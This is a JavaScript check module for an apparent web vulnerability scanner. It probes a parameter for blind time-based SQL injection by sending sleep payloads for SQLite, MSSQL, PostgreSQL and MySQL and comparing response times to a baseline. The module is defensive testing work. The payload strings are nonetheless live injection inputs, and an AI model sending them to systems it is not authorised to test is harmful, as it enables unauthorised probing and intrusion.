'use strict';

module.exports = {
  id: 'sqli-time',
  name: 'SQL injection (time-based)',
  category: 'Injection',
  severity: 'High',
  description: 'Sends database-specific sleep payloads and compares the response time to a baseline. Time-based injection is slower and noisier, but it still proves the parameter reaches the query when the response is blind.',
  tags: ['sqli', 'blind', 'time'],
  intrusive: true,
  params: [
    { name: 'path', label: 'Endpoint path', default: '/sqli', placeholder: '/product' },
    { name: 'param', label: 'Parameter', default: 'id' },
    { name: 'value', label: 'Base value', default: '1' },
    { name: 'delayMs', label: 'Sleep (ms)', type: 'number', default: 2500 },
  ],
  async run(ctx) {
    const path = String(ctx.params.path || '/sqli');
    const param = String(ctx.params.param || 'id');
    const value = String(ctx.params.value || '1');
    const delay = Math.max(1000, Math.min(6000, Number(ctx.params.delayMs) || 2500));
    const get = async (suffix) => {
      const url = `${path}${path.includes('?') ? '&' : '?'}${encodeURIComponent(param)}=${encodeURIComponent(value + suffix)}`;
      return ctx.http(url, { timeoutMs: delay + 6000 });
    };
    const baseline = await get('');
    if (!baseline.ok) { ctx.log(`baseline failed: ${baseline.error}`); return; }
    const payloads = [
      { db: 'sqlite', suffix: ` AND sleep(${delay})` },
      { db: 'mssql', suffix: `'; WAITFOR DELAY '0:0:${Math.ceil(delay / 1000)}'--` },
      { db: 'postgres', suffix: `' AND pg_sleep(${(delay / 1000).toFixed(1)})--` },
      { db: 'mysql', suffix: `' AND SLEEP(${(delay / 1000).toFixed(1)})--` },
    ];
    for (const payload of payloads) {
      const res = await get(payload.suffix);
      if (!res.ok && res.error === 'timeout') {
        ctx.log(`${payload.db}: request hit the client timeout (possible, not proven)`);
        continue;
      }
      if (!res.ok) { ctx.log(`${payload.db}: ${res.error}`); continue; }
      const delta = res.timeMs - baseline.timeMs;
      ctx.log(`${payload.db} → ${res.timeMs}ms (baseline ${baseline.timeMs}ms, delta ${delta}ms)`);
      if (delta < delay * 0.7) continue;
      ctx.finding({
        severity: 'High',
        title: `Time-based SQL injection in "${param}" (${payload.db})`,
        endpoint: res.url,
        param,
        payload: value + payload.suffix,
        confidence: 'likely',
        evidence: { db: payload.db, baselineMs: baseline.timeMs, payloadMs: res.timeMs, deltaMs: delta },
      });
      return;
    }
  },
};
